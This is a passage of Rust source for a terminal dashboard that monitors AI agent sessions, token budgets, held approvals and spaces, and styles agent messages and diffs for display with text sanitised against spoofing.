    btns.push(Span::raw("  "));
    x = x.saturating_add(2);

    let rej_lbl = format!(" ✕ Reject {id} ");
    let rw = rej_lbl.chars().count() as u16;
    app.hits.hold_reject = Some((Rect { x, y: btn_y, width: rw, height: 1 }, hold.hold.clone()));
    btns.push(Span::styled(rej_lbl, Style::default().fg(Color::Black).bg(Color::Red).add_modifier(Modifier::BOLD)));
    x = x.saturating_add(rw);

    btns.push(Span::raw("  "));
    x = x.saturating_add(2);

    let esc_lbl = " Esc Close ";
    let ew = esc_lbl.chars().count() as u16;
    app.hits.hold_close = Some(Rect { x, y: btn_y, width: ew, height: 1 });
    btns.push(Span::styled(esc_lbl, Style::default().fg(Color::Gray).add_modifier(Modifier::REVERSED)));

    btns.push(Span::styled(format!("   or /approve {id} · /reject {id}"), Style::default().fg(Color::DarkGray)));

    f.render_widget(
        Paragraph::new(vec![Line::from(Span::styled(rule, Style::default().fg(Color::DarkGray))), Line::from(btns)]),
        sections[2],
    );
}

fn gardener_key(k: &Kernel) -> Option<String> {
    let agents = k.store.agent_keys().ok()?;
    agents.iter().find(|(name, _)| name == "gardener").map(|(_, key)| key.clone())
}

fn short_model(model: &str) -> String {
    let clean = prompt::for_terminal(model);
    let trimmed = clean.strip_prefix("claude-").unwrap_or(&clean);
    // Trim trailing 8-digit date stamp like `-20251001`
    let without_date = match trimmed.rsplit_once('-') {
        Some((head, tail)) if tail.len() == 8 && tail.chars().all(|c| c.is_ascii_digit()) => head,
        _ => trimmed,
    };
    without_date.to_string()
}

fn fmt_dur_ms(ms: u64) -> String {
    let s = ms / 1000;
    if s >= 3600 {
        let h = s / 3600;
        let m = (s % 3600) / 60;
        if m == 0 { format!("{h}h") } else { format!("{h}h{m}m") }
    } else if s >= 60 {
        let m = s / 60;
        let rem = s % 60;
        if rem == 0 { format!("{m}m") } else { format!("{m}m{rem}s") }
    } else {
        format!("{s}s")
    }
}

/// A filter and a timer can both wake the same agent. Give the timers their own
/// row so a long space name cannot push the countdown off the edge of the card.
fn humanize_subs(subs: &[Sub], agent_key: &str, space_names: &HashMap<String, String>, now: u64, timer_floor_ms: u64) -> Vec<String> {
    let named = kernel::lens::mention(agent_key);
    let mut parts = Vec::new();
    let mut timers = Vec::new();
    for sub in subs {
        if let Some(ms) = sub.timer {
            let interval = ms.max(timer_floor_ms);
            timers.push((sub.armed().saturating_add(interval), interval, sub.repeat));
        }
        let piece = match &sub.filter {
            Some(f) if f.tags.contains(&named) && f.tags.len() == 1 => {
                let spaces = format_filter_spaces(&f.spaces, space_names);
                if spaces.is_empty() {
                    "on @mention".to_string()
                } else {
                    format!("on @mention in {spaces}")
                }
            }
            Some(f) => {
                let spaces = format_filter_spaces(&f.spaces, space_names);
                let tags: Vec<String> = f
                    .tags
                    .iter()
                    .map(|t| if t == &named { "@mention".to_string() } else { prompt::for_terminal(t) })
                    .collect();
                let mut desc = if spaces.is_empty() { "watching events".to_string() } else { format!("watching {spaces}") };
                if !tags.is_empty() {
                    desc.push_str(&format!(" ({})", tags.join(", ")));
                } else if let Some(origin) = f.origin {
                    desc.push_str(&format!(" ({})", origin.as_str()));
                }
                if let Some(n) = sub.count {
                    desc.push_str(&format!(" ×{n}"));
                }
                desc
            }
            None => continue,
        };
        if !parts.contains(&piece) {
            parts.push(piece);
        }
    }
    let mut rows = Vec::new();
    if !parts.is_empty() {
        rows.push(parts.join(" · "));
    }
    if !timers.is_empty() {
        timers.sort_unstable();
        timers.dedup();
        let mut descriptions = Vec::new();
        for (due, interval, repeat) in timers {
            let when = if due > now {
                format!("in {}", fmt_dur_ms((due - now).max(1000)))
            } else {
                "due".to_string()
            };
            descriptions.push(if repeat {
                format!("every {} ({when})", fmt_dur_ms(interval))
            } else {
                format!("timer {when}")
            });
        }
        let prefix = if parts.is_empty() { "" } else { "or " };
        rows.push(format!("{prefix}{}", descriptions.join(" · ")));
    }
    rows
}

fn format_filter_spaces(spaces: &[String], space_names: &HashMap<String, String>) -> String {
    spaces
        .iter()
        .map(|id| match space_names.get(id) {
            Some(name) => format!("#{}", prompt::for_terminal(name)),
            None if id == kernel::KERNEL_SPACE => "#kernel".to_string(),
            None => format!("#{}", &id[..id.len().min(8)]),
        })
        .collect::<Vec<_>>()
        .join(", ")
}

/// Split `"label 1a2b3c4d"` into `("label", Some("1a2b3c4d"))` while preserving the 8-hex T3 key
/// beside every agent label so the label can be styled prominently and the key subtly.
fn split_name_key(name: &str) -> (&str, Option<&str>) {
    if let Some((head, tail)) = name.rsplit_once(' ') {
        if tail.len() == 8 && tail.bytes().all(|b| b.is_ascii_hexdigit()) {
            return (head, Some(tail));
        }
    }
    (name, None)
}

/// The built-in tidy agent's stored label is still "gardener" (older builds look for it); only
/// what the sidebar shows says "tidy", and the key's start stays beside it.
fn display_label(label: String, role: Option<&'static str>) -> String {
    if role != Some("tidy") {
        return label;
    }
    match split_name_key(&label).1 {
        Some(key8) => format!("tidy {key8}"),
        None => "tidy".into(),
    }
}

/// Per agent: reported tokens on `basis`, closed context-size estimates, and how many closed
/// sessions reported nothing. Open sessions are excluded here and surfaced separately from `live.json`.
fn tally_tokens(sessions: &[Sat], basis: Basis) -> HashMap<String, AgentTokens> {
    let mut by_agent: HashMap<String, DailyUsage> = HashMap::new();
    for s in sessions.iter().filter(|s| s.how.is_some()) {
        by_agent.entry(s.agent.clone()).or_default().add(&s.usage);
    }
    by_agent
        .into_iter()
        .map(|(agent, u)| {
            (
                agent,
                AgentTokens {
                    reported: u.reported(basis),
                    estimated: u.estimated_context,
                    unreported: u.unreported_sessions as usize,
                },
            )
        })
        .collect()
}

// A node can close a wake and start its successor before replacing live.json.
// Read the file first, then take the open wakes and the closed charges together.
fn session_usage(k: &Kernel, now: u64) -> Result<(Vec<Sat>, Vec<LiveSession>, DailyUsage)> {
    let used = kernel::node::UsedToday::read(k, now, k.budget_basis)?;
    Ok((used.sessions, used.live, used.closed))
}

/// Pulse's view of the sessions: open ones and those closed inside its horizon, each with what
/// its close record settled kept apart from any estimate, and each agent's last reported
/// context at close. A script runs no model: it has no usage to report or miss.
fn pulse_sessions(sessions: &[Sat], agents: &[kernel::agent::Agent], basis: Basis, now: u64) -> (Vec<pulse::model::SessionMark>, HashMap<String, (u64, u64)>) {
    let by_id: HashMap<&str, &kernel::agent::Agent> = agents.iter().map(|a| (a.id.as_str(), a)).collect();
    let since = now.saturating_sub(pulse::model::HORIZON_MS);
    let mut marks = Vec::new();
    let mut last_ctx = HashMap::new();
    let mut latest_ctx: HashMap<String, u64> = HashMap::new();
    for s in sessions {
        let Some(agent) = by_id.get(s.agent.as_str()) else { continue };
        let ctx_end = s.usage.get("context_end").copied();
        let ctx_window = s.usage.get("context_window").copied().filter(|w| *w > 0);
        // the latest close that reported its context, whatever order the records come in
        if let (Some(used), Some(window), Some(_), Some(closed)) = (ctx_end, ctx_window, s.how, s.closed_at) {
            let latest = latest_ctx.entry(agent.key.clone()).or_insert(0);
            if closed >= *latest {
                *latest = closed;
                last_ctx.insert(agent.key.clone(), (used, window));
            }
        }
        if s.how.is_some() && s.closed_at.is_none_or(|c| c < since) {
            continue;
        }
        let script = agent.script.is_some();
        let mut day = DailyUsage::default();
        if s.how.is_some() && !script {
            day.add(&s.usage);
        }
        let reported = s.usage.get("reported_tokens").is_some_and(|n| *n > 0);
        marks.push(pulse::model::SessionMark {
            agent: agent.key.clone(),
            opened: s.opened_at,
            closed: s.how.and(s.closed_at),
            how: s.how.map(How::as_str),
            settled: (reported && !script).then(|| day.reported(basis)),
            estimated: day.estimated_context,
            unreported: day.unreported_sessions > 0,
            ctx_end: s.how.and(ctx_end),
            ctx_window: s.how.and(ctx_window),
            tools: s.how.and(s.usage.get("tool_calls").copied()),
        });
    }
    let over = marks.len().saturating_sub(pulse::model::MAX_SESSIONS);
    marks.drain(..over);
    (marks, last_ctx)
}

fn build_snapshot(k: &Kernel, reader: &kernel::Session, folder_name: &str, who: &Who, timer_floor_ms: u64) -> Result<Snapshot> {
    let now = kernel::kernel::wall_clock();
    let names = &who.names;
    let (sessions, live, usage) = session_usage(k, now)?;
    let live_by_agent: HashMap<&str, &LiveSession> = live.iter().map(|l| (l.agent.as_str(), l)).collect();
    let bodies_map = body::bodies(&k.store).unwrap_or_default();
    let gardener = gardener_key(k);

    let space_names: HashMap<String, String> = names.all_spaces().into_iter().collect();

    let mut sess_count: HashMap<String, usize> = HashMap::new();
    let sess_tokens = tally_tokens(&sessions, k.budget_basis);
    let mut sess_last_how: HashMap<String, How> = HashMap::new();
    let mut sess_open: HashMap<String, u64> = HashMap::new();
    for s in &sessions {
        *sess_count.entry(s.agent.clone()).or_default() += 1;
        if let Some(how) = s.how {
            sess_last_how.insert(s.agent.clone(), how);
            sess_open.remove(&s.agent);
        } else {
            sess_open.insert(s.agent.clone(), s.opened_at);
        }
    }

    let agent_list = k.agents().unwrap_or_default();
    let (pulse_sessions, last_ctx) = pulse_sessions(&sessions, &agent_list, k.budget_basis, now);
    let mut threads = Vec::new();
    let mut records = kernel::worktree::Worktrees::read(&k.store.state);
    let mut trees = HashMap::new();
    for agent in agent_list.iter() {
        if let Some(record) = records.remove(&agent.id) {
            trees.insert(agent.key.clone(), record);
        }
        // T3: a label never stands alone: the key's start is beside it
        let label = who.name(&agent.key);
        let subs = k.live_subs(&agent.key).unwrap_or_default();
        let waits = humanize_subs(&subs, &agent.key, &space_names, now, timer_floor_ms);
        let count = sess_count.get(&agent.id).copied().unwrap_or(0);
        let tok = if agent.script.is_some() { AgentTokens::default() } else { sess_tokens.get(&agent.id).copied().unwrap_or_default() };
        let clean_spawn = k.spawn_is_clean(&agent.key).unwrap_or(false);
        let spec = bodies_map.get(&agent.body);
        let model = (if clean_spawn { agent.model.as_deref() } else { None })
            .or_else(|| spec.and_then(|s| s.model.as_deref()))
            .map(short_model);
        let effort = (if clean_spawn { agent.effort.as_deref() } else { None })
            .or_else(|| spec.and_then(|s| s.effort.as_deref()))
            .map(prompt::for_terminal);
        let role = if who.is_orchestrator(&agent.key) {
            Some("lead")
        } else if gardener.as_deref() == Some(agent.key.as_str()) {
            Some("tidy")
        } else if agent.script.is_some() {
            Some("script")
        } else {
            None
        };
        let label = display_label(label, role);
        let last_failed = match sess_last_how.get(&agent.id) {
            Some(How::Ended) | None => None,
            Some(other) => Some(other.as_str()),
        };
        if let Some(l) = live_by_agent.get(agent.id.as_str()) {
            threads.push(ThreadRow {
                label,
                key: agent.key.clone(),
                parent: Some(agent.by.clone()),
                body: agent.body.clone(),
                model,
                effort,
                role,
                state: AgentState::Running,
                elapsed_s: now.saturating_sub(l.opened_at) / 1000,
                tool_calls: l.tool_calls,
                last_tool: l.last_tool.clone(),
                sessions: count,
                tokens: tok.reported,
                estimated: tok.estimated,
                live_estimate: if agent.script.is_some() { 0 } else { l.budget_estimate.unwrap_or(0) },
                unreported: tok.unreported,
                last_failed,
                waits,
            });
        } else if let Some(&opened_at) = sess_open.get(&agent.id) {
            // Latest session is still open in the log even if `live.json` is missing/stale (e.g.
            // during a node restart): keep it Running rather than collapsing it as Unarmed.
            threads.push(ThreadRow {
                label,
                key: agent.key.clone(),
                parent: Some(agent.by.clone()),
                body: agent.body.clone(),
                model,
                effort,
                role,
                state: AgentState::Running,
                elapsed_s: now.saturating_sub(opened_at) / 1000,
                tool_calls: 0,
                last_tool: None,
                sessions: count,
                tokens: tok.reported,
                estimated: tok.estimated,
                live_estimate: 0,
                unreported: tok.unreported,
                last_failed,
                waits,
            });
        } else {
            let (state, waits) = if !subs.is_empty() {
                (AgentState::Armed, waits)
            } else if count == 0 {
                (AgentState::Pending, vec!["not yet run".to_string()])
            } else if last_failed.is_some() {
                (AgentState::Unarmed, vec!["unarmed".to_string()])
            } else {
                (AgentState::Unarmed, waits)
            };
            threads.push(ThreadRow {
                label,
                key: agent.key.clone(),
                parent: Some(agent.by.clone()),
                body: agent.body.clone(),
                model,
                effort,
                role,
                state,
                elapsed_s: 0,
                tool_calls: 0,
                last_tool: None,
                sessions: count,
                tokens: tok.reported,
                estimated: tok.estimated,
                live_estimate: 0,
                unreported: tok.unreported,
                last_failed,
                waits,
            });
        }
    }
    threads.sort_by(|a, b| {
        let tier = |t: &ThreadRow| match t.state {
            AgentState::Running => 0,
            AgentState::Pending => 1,
            AgentState::Armed => match t.role {
                Some("lead") => 2,
                Some("tidy") => 3,
                _ => 4,
            },
            AgentState::Unarmed if t.last_failed.is_some() => 5,
            AgentState::Unarmed => 6,
        };
        tier(a).cmp(&tier(b)).then_with(|| b.tokens.cmp(&a.tokens)).then_with(|| a.label.cmp(&b.label))
    });

    let holds: Vec<HoldRow> = k
        .cards(now)
        .unwrap_or_default()
        .into_iter()
        .filter(|c| c.state == HoldState::Waiting)
        .map(|c| {
            let summary = if c.kind == crate::config_outbox::KIND {
                c.text
                    .as_deref()
                    .and_then(crate::config_outbox::describe)
                    .map(|s| prompt::for_terminal(&s).chars().take(72).collect())
            } else {
                None
            }
            .or_else(|| {
                c.text.as_deref().and_then(|t| {
                    let mut non_empty = t.lines().map(str::trim).filter(|l| !l.is_empty());
                    let first = non_empty.next()?;
                    let raw = if is_hex64(first) {
                        match non_empty.next() {
                            Some(second) => format!("{} · {}", &first[..8], prompt::for_terminal(second)),
                            None => first[..8].to_string(),
                        }
                    } else {
                        compact_hashes_str(&prompt::for_terminal(first))
                    };
                    Some(raw.chars().take(72).collect())
                })
            })
            .unwrap_or_else(|| format!("{} bytes", c.size));
            let all_whole = c.all_whole();
            let full = hold_text(&c, &who.name(&c.by));
            HoldRow {
                hold: c.hold,
                kind: prompt::for_terminal(&c.kind),
                by: who.name(&c.by),
                tainted: c.tainted,
                shown: c.shown,
                all_whole,
                summary,
                full,
            }
        })
        .collect();

    let gates: HashSet<String> = k.gates().unwrap_or_default().into_iter().map(|g| g.space).collect();
    let outboxes: HashSet<String> = k.outboxes().unwrap_or_default().into_iter().map(|o| o.space).collect();
    let mut spaces = Vec::new();
    for (id, name) in names.all_spaces() {
        if id == kernel::KERNEL_SPACE || name.starts_with("journal-") {
            continue;
        }
        let badge = if gates.contains(&id) {
            "gated".to_string()
        } else if outboxes.contains(&id) {
            "outbox".to_string()
        } else {
            String::new()
        };
        let count = reader
            .query(&Filter { spaces: vec![id.clone()], ..Filter::default() }, &kernel::Cursor::default(), 500)
            .map(|(v, _)| v.len())
            .unwrap_or(0);
        spaces.push(SpaceRow { id: id.clone(), name: prompt::for_terminal(&name), badge, count });
    }
    // Pin `main` first, then `work`, `patches`, `out`, `config`, then alphabetical
    spaces.sort_by(|a, b| {
        let rank = |n: &str| match n {
            "main" => 0,
            "work" => 1,
            "patches" => 2,
            "out" => 3,
            "config" => 4,
            _ => 5,
        };
        rank(&a.name).cmp(&rank(&b.name)).then_with(|| a.name.cmp(&b.name))
    });

    let bodies: Vec<String> = bodies_map
        .into_iter()
        .map(|(name, spec)| {
            let mut tags = Vec::new();
            if let Some(m) = spec.model {
                tags.push(short_model(&m));
            }
            if let Some(e) = spec.effort {
                tags.push(prompt::for_terminal(&e));
            }
            if tags.is_empty() {
                name
            } else {
                format!("{name} ({})", tags.join("·"))
            }
        })
        .collect();
    let tokens_used = usage.charged(k.budget_basis);
    let tokens_budget = k.budget().unwrap_or(None);
    let schedules = k.schedules(kernel::wake::Config::default().timer_floor_ms).unwrap_or_default();

    let live_names = live.iter().map(|l| who.name(&l.key)).collect();
    Ok(Snapshot {
        trees,
        folder_name: folder_name.to_string(),
        live_names,
        live,
        threads,
        holds,
        spaces,
        bodies,
        budget_basis: k.budget_basis,
        tokens_used,
        tokens_budget,
        pulse_sessions,
        last_ctx,
        schedules,
        schedules_at_ms: now,
    })
}

fn fmt_tokens(n: u64) -> String {
    if n >= 1_000_000 {
        format!("{:.1}M", n as f64 / 1_000_000.0)
    } else if n >= 1_000 {
        format!("{:.0}k", n as f64 / 1_000.0)
    } else {
        n.to_string()
    }
}

fn draw(f: &mut Frame, app: &mut App) {
    app.hits = HitTargets::default();
    if app.pulse.open {
        pulse::draw(f, app);
        return;
    }
    let area = f.area();
    let wide = area.width >= 120;
    let medium = !wide && area.width >= 86;
    let header = header_lines(app, area.width, wide, medium);
    let root = Layout::default()
        .direction(Direction::Vertical)
        .constraints([Constraint::Length(header.len() as u16), Constraint::Min(6)])
        .split(area);
    f.render_widget(Paragraph::new(header), root[0]);
    if let Some(panel) = &mut app.panel {
        panel.draw(f, root[1], &app.snap, &mut app.hits);
        return;
    }

    if wide {
        let cols = Layout::default()
            .direction(Direction::Horizontal)
            .constraints([Constraint::Length(if area.width >= 148 { 31 } else { 29 }), Constraint::Min(50), Constraint::Length(if area.width >= 148 { 44 } else { 36 })])
            .split(root[1]);
        draw_nav_pane(f, cols[0], app, true);
        draw_main_pane(f, cols[1], app, false);
        draw_agents_pane(f, cols[2], app, true);
    } else if medium {
        let cols = Layout::default()
            .direction(Direction::Horizontal)
            .constraints([Constraint::Percentage(66), Constraint::Percentage(34)])
            .split(root[1]);
        draw_main_pane(f, cols[0], app, false);
        draw_compact_right_pane(f, cols[1], app);
    } else {
        draw_main_pane(f, root[1], app, true);
    }
}

fn header_lines(app: &App, width: u16, wide: bool, medium: bool) -> Vec<Line<'static>> {
    let active = active_count(&app.snap);
    let pending = app.snap.threads.iter().filter(|t| t.state == AgentState::Pending).count();
    let armed = app.snap.threads.iter().filter(|t| t.state == AgentState::Armed).count();
    let failed = app.snap.threads.iter().filter(|t| t.state == AgentState::Unarmed && t.last_failed.is_some()).count();
    let unarmed = app.snap.threads.iter().filter(|t| t.collapsed()).count();
    let owed_alerts = app.snap.schedules.iter().filter(|s| s.attention(app.snap.schedules_at_ms).is_some()).count();
    let owed_severe = app.snap.schedules.iter().any(|s| matches!(s.attention(app.snap.schedules_at_ms), Some("failed" | "lost" | "stopped" | "needs_review")));

    let dot_style = if active > 0 {
        Style::default().fg(Color::Green).add_modifier(Modifier::BOLD)
    } else if failed > 0 || owed_severe {
        Style::default().fg(Color::Red).add_modifier(Modifier::BOLD)
    } else if !app.snap.holds.is_empty() || owed_alerts > 0 {
        Style::default().fg(Color::Yellow).add_modifier(Modifier::BOLD)
    } else {
        Style::default().fg(Color::Gray)
    };

    let mut counts = Vec::new();
    if active > 0 {
        counts.push(format!("{active} live"));
    }
    if pending > 0 {
        counts.push(format!("{pending} pending"));
    }
    if armed > 0 || (active == 0 && pending == 0) {
        counts.push(format!("{armed} armed"));
    }
    if failed > 0 {
        counts.push(format!("{failed} failed"));
    }
    if unarmed > 0 {
        counts.push(format!("{unarmed} unarmed"));
    }

    let mut spans = vec![
        Span::styled(" ● ", dot_style),
        Span::styled(NAME, Style::default().add_modifier(Modifier::BOLD)),
        Span::styled(format!(" · {}  ", app.snap.folder_name), Style::default().fg(Color::Gray)),
        Span::styled(counts.join(" · "), Style::default().fg(if active > 0 { Color::Green } else if failed > 0 { Color::Red } else { Color::Gray })),
    ];
    if !app.snap.holds.is_empty() {
        spans.push(Span::styled(
            format!("  │  ▲ {} held", app.snap.holds.len()),
            Style::default().fg(Color::Yellow).add_modifier(Modifier::BOLD),
        ));
    }
    if owed_alerts > 0 {
        spans.push(Span::styled(
            format!("  │  ▲ {owed_alerts} owed"),
            Style::default().fg(if owed_severe { Color::Red } else { Color::Yellow }).add_modifier(Modifier::BOLD),
        ));
    }
    if app.unread_main > 0 {
        spans.push(Span::styled(
            format!("  │  ● {} new in #{}", app.unread_main, prompt::FIRST_SPACE),
            Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD),
        ));
    }
    if app.notify_mode == NotifyMode::Off {
        spans.push(Span::styled("  │  notify off", Style::default().fg(Color::DarkGray)));
    }
    let width = width as usize;
    let mut status = Line::from(spans);
    if !wide || app.panel.is_some() {
        let (budget, color) = budget_summary(&app.snap);
        let gap = width.saturating_sub(status.width() + Span::raw(&budget).width() + 1);
        status.push_span(" ".repeat(gap.max(1)));
        status.push_span(Span::styled(budget, Style::default().fg(color)));
    }

    let mut keys = Vec::new();
    if app.panel.is_some() {
        keys.push(("Esc", "Close"));
    } else {
        keys.push((if width < 81 { "S-Tab" } else { "Shift-Tab" }, "Spaces"));
        keys.push(("Ctrl-L", "Pulse"));
    }
    keys.extend([("Ctrl-B", "Brief"), ("Ctrl-W", "Worktrees")]);
    if app.panel.is_none() {
        keys.push(("Ctrl-O", "Tools"));
        if !app.snap.schedules.is_empty() {
            keys.push(("/owed", ""));
        }
        keys.extend([("/budget", ""), ("/config", "")]);
        if medium { keys.push(("Tab", "Nav")); }
        // the least needed last, so a narrow row drops them before the others
        if width >= 106 {
            keys.extend([("Ctrl-T", "Tree"), ("Ctrl-G", "Unarmed")]);
        }
    }
    keys.push(("Ctrl-C", "Quit"));

    // Keep each key with its label. On small screens, use terminal control notation.
    let compact = width < 124;
    let mut hints = Line::default();
    // the way out keeps its place: what does not fit beside it is dropped first
    let quit = if compact { "^C Quit".len() + 1 } else { "Ctrl-C Quit".len() + 2 };
    let last = keys.len().saturating_sub(1);
    for (i, &(key, label)) in keys.iter().enumerate() {
        let key = if compact { key.replace("Ctrl-", "^") } else { key.to_string() };
        let gap = if hints.width() == 0 || compact { 1 } else { 2 };
        let reserve = if i < last { quit } else { 0 };
        if hints.width() + gap + key.len() + label.len() + 1 + reserve > width { continue; }
        hints.push_span(" ".repeat(gap));
        hints.push_span(Span::styled(key, Style::default().fg(Color::Gray)));
        if !label.is_empty() {
            hints.push_span(Span::styled(format!(" {label}"), Style::default().fg(Color::DarkGray)));
        }
    }

    let gap = width.saturating_sub(status.width() + hints.width() + 1);
    if gap >= 3 {
        status.push_span(" ".repeat(gap));
        status.spans.extend(hints.spans);
        vec![status]
    } else {
        vec![status, hints]
    }
}

fn is_hex64(s: &str) -> bool {
    s.len() == 64 && s.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
}

fn compact_hashes_str(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let bytes = text.as_bytes();
    let mut i = 0;
    let mut plain_start = 0;
    while i < bytes.len() {
        let is_hex = matches!(bytes[i], b'0'..=b'9' | b'a'..=b'f');
        if is_hex && (i == 0 || !bytes[i - 1].is_ascii_alphanumeric()) {
            let mut j = i;
            while j < bytes.len() && matches!(bytes[j], b'0'..=b'9' | b'a'..=b'f') {
                j += 1;
            }
            if j - i == 64 && (j == bytes.len() || !bytes[j].is_ascii_alphanumeric()) {
                out.push_str(&text[plain_start..i]);
                out.push_str(&text[i..i + 8]);
                i = j;
                plain_start = j;
                continue;
            }
            i = j;
            continue;
        }
        i += 1;
    }
    out.push_str(&text[plain_start..]);
    out
}

/// Render a line of text with any standalone 64-hex ids compacted to dimmed 8-hex prefixes.
fn styled_compact_hashes(text: &str, base: Style) -> Vec<Span<'static>> {
    let mut out = Vec::new();
    let bytes = text.as_bytes();
    let mut i = 0;
    let mut plain_start = 0;
    while i < bytes.len() {
        let is_hex = matches!(bytes[i], b'0'..=b'9' | b'a'..=b'f');
        if is_hex && (i == 0 || !bytes[i - 1].is_ascii_alphanumeric()) {
            let mut j = i;
            while j < bytes.len() && matches!(bytes[j], b'0'..=b'9' | b'a'..=b'f') {
                j += 1;
            }
            let len = j - i;
            let at_end = j == bytes.len() || !bytes[j].is_ascii_alphanumeric();
            if len == 64 && at_end {
                if i > plain_start {
                    out.push(Span::styled(text[plain_start..i].to_string(), base));
                }
                out.push(Span::styled(text[i..i + 8].to_string(), Style::default().fg(Color::DarkGray)));
                i = j;
                plain_start = j;
                continue;
            }
            i = j;
            continue;
        }
        i += 1;
    }
    if plain_start < text.len() {
        out.push(Span::styled(text[plain_start..].to_string(), base));
    }
    out
}

/// Lightweight token highlighting for a line inside a fenced code block (U3: spaces only, no frame glyphs).
fn styled_code_line(raw: &str, indent: &str, lang: &str) -> Line<'static> {
    let mut spans: Vec<Span<'static>> = vec![Span::raw(format!("{indent}  "))];
    let trimmed = raw.trim_start();
    if trimmed.starts_with("//") || (trimmed.starts_with('#') && !matches!(lang, "rust" | "rs" | "c" | "cpp")) {
        spans.push(Span::styled(raw.to_string(), Style::default().fg(Color::DarkGray).add_modifier(Modifier::ITALIC)));
        return Line::from(spans);
    }

    const CODE_KW: [&str; 32] = [
        "fn", "pub", "let", "mut", "struct", "enum", "impl", "trait", "match", "if", "else", "for", "while", "loop",
        "return", "use", "mod", "async", "await", "const", "type", "def", "class", "import", "from", "try", "except",
        "true", "false", "null", "None", "Some",
    ];
    let bytes = raw.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        // Inline comment
        if bytes[i] == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
            spans.push(Span::styled(raw[i..].to_string(), Style::default().fg(Color::DarkGray).add_modifier(Modifier::ITALIC)));
            break;
        }
        // Quoted string (or JSON key)
        if bytes[i] == b'"' || bytes[i] == b'\'' {
            let q = bytes[i];
            let start = i;
            i += 1;
            while i < bytes.len() {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    i += 2;
                    continue;
                }
                if bytes[i] == q {
                    i += 1;
                    break;
                }
                i += 1;
            }
            let after = raw[i..].trim_start();
            let col = if q == b'"' && after.starts_with(':') { Color::Cyan } else { Color::Green };
            spans.push(Span::styled(raw[start..i].to_string(), Style::default().fg(col)));
            continue;
        }
        // Word (keyword or identifier)
        if bytes[i].is_ascii_alphabetic() || bytes[i] == b'_' {
            let start = i;
            while i < bytes.len() && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_') {
                i += 1;
            }
            let word = &raw[start..i];
            if CODE_KW.contains(&word) {
                spans.push(Span::styled(word.to_string(), Style::default().fg(Color::Magenta)));
            } else if word.chars().next().is_some_and(|c| c.is_ascii_uppercase()) {
                spans.push(Span::styled(word.to_string(), Style::default().fg(Color::Yellow)));
            } else {
                spans.push(Span::styled(word.to_string(), Style::default().fg(Color::LightBlue)));
            }
            continue;
        }
        // Numbers
        if bytes[i].is_ascii_digit() {
            let start = i;
            while i < bytes.len() && (bytes[i].is_ascii_hexdigit() || matches!(bytes[i], b'.' | b'_' | b'x')) {
                i += 1;
            }
            spans.push(Span::styled(raw[start..i].to_string(), Style::default().fg(Color::Yellow)));
            continue;
        }
        // Punctuation / whitespace run
        let start = i;
        let step = raw[i..].chars().next().map_or(1, char::len_utf8);
        i += step;
        spans.push(Span::styled(raw[start..i].to_string(), Style::default().fg(Color::Gray)));
    }
    Line::from(spans)
}

/// Syntax-highlight a body of text (unified diffs, fenced code blocks, inline `code`,
/// **bold**, headings, blockquotes, list bullets, `#spaces`, `@mentions`, file paths,
/// compacted 64-hex hashes, and swarm verdict keywords).
fn styled_body_lines(body: &str, indent: &str, recipients: &[String]) -> Vec<Line<'static>> {
    let mut remaining: Vec<_> = recipients.iter().map(String::as_str).collect();
    let mut out = Vec::new();
    let mut in_fence = false;
    let mut fence_lang = String::new();
    let mut is_diff = false;

    for raw in body.lines() {
        let trimmed = raw.trim_start();
        if let Some(after_fence) = trimmed.strip_prefix("```") {
            if !in_fence {
                in_fence = true;
                fence_lang = after_fence.trim().to_ascii_lowercase();
                is_diff = matches!(fence_lang.as_str(), "diff" | "patch");
            } else {
                in_fence = false;
                is_diff = false;
                fence_lang.clear();
            }
            // U3: keep literal fence text; never draw box-drawing frame glyphs from agent text.
            out.push(Line::from(Span::styled(format!("{indent}{raw}"), Style::default().fg(Color::DarkGray))));
            continue;
        }

        // Unified diff line styling
        if !in_fence {
            if raw.starts_with("diff --git ") || raw.starts_with("--- a/") || raw.starts_with("@@ ") {
                is_diff = true;
            } else if !raw.starts_with([' ', '+', '-', '\\']) && !raw.starts_with("index ") && !raw.starts_with("... (+") {
                is_diff = false;
            }
        }
        if is_diff {
            let style = if raw.starts_with("diff --git ") || raw.starts_with("--- ") || raw.starts_with("+++ ") {
                Style::default().fg(Color::Yellow).add_modifier(Modifier::BOLD)
            } else if raw.starts_with("index ") {
                Style::default().fg(Color::DarkGray)
            } else if raw.starts_with("@@ ") {
                Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)
            } else if raw.starts_with('+') {
                Style::default().fg(Color::Green)
            } else if raw.starts_with('-') {
                Style::default().fg(Color::Red)
            } else if raw.starts_with("... (+") {
                Style::default().fg(Color::DarkGray)
            } else {
                Style::default().fg(Color::Gray)
            };
            out.push(Line::from(Span::styled(format!("{indent}{raw}"), style)));
            continue;
        }

        if in_fence {
            out.push(styled_code_line(raw, indent, &fence_lang));
            continue;
        }

        // U3: keep literal horizontal rule text (`---`) instead of synthesizing frame glyphs.
        if trimmed.len() >= 3 && trimmed.chars().all(|c| c == '-') {
            out.push(Line::from(Span::styled(format!("{indent}{raw}"), Style::default().fg(Color::DarkGray))));
            continue;
        }

        // Markdown / structured prose styling
        let mut spans: Vec<Span<'static>> = vec![Span::raw(indent.to_string())];

        // U3: keep `#` in headings so agent text cannot mimic UI headers.
        let heading = trimmed.trim_start_matches('#');
        if (1..=6).contains(&(trimmed.len() - heading.len())) && heading.starts_with([' ', '\t']) {
            spans.push(Span::styled(raw.to_string(), Style::default().add_modifier(Modifier::BOLD)));
            out.push(Line::from(spans));
            continue;
        }

        // U3: keep literal `> ` prefix on blockquotes instead of drawing `│ `.
        if let Some(quoted) = trimmed.strip_prefix("> ") {
            spans.push(Span::styled("> ", Style::default().fg(Color::DarkGray)));
            spans.push(Span::styled(quoted.to_string(), Style::default().fg(Color::Gray).add_modifier(Modifier::ITALIC)));
            out.push(Line::from(spans));
            continue;
        }

        // Leading list bullet or numbered item
        let mut rest = raw;
        let leading_spaces = raw.len() - trimmed.len();
        if let Some(after) = trimmed.strip_prefix("- ").or_else(|| trimmed.strip_prefix("* ")) {
            if leading_spaces > 0 {
                spans.push(Span::raw(" ".repeat(leading_spaces.min(6))));
            }
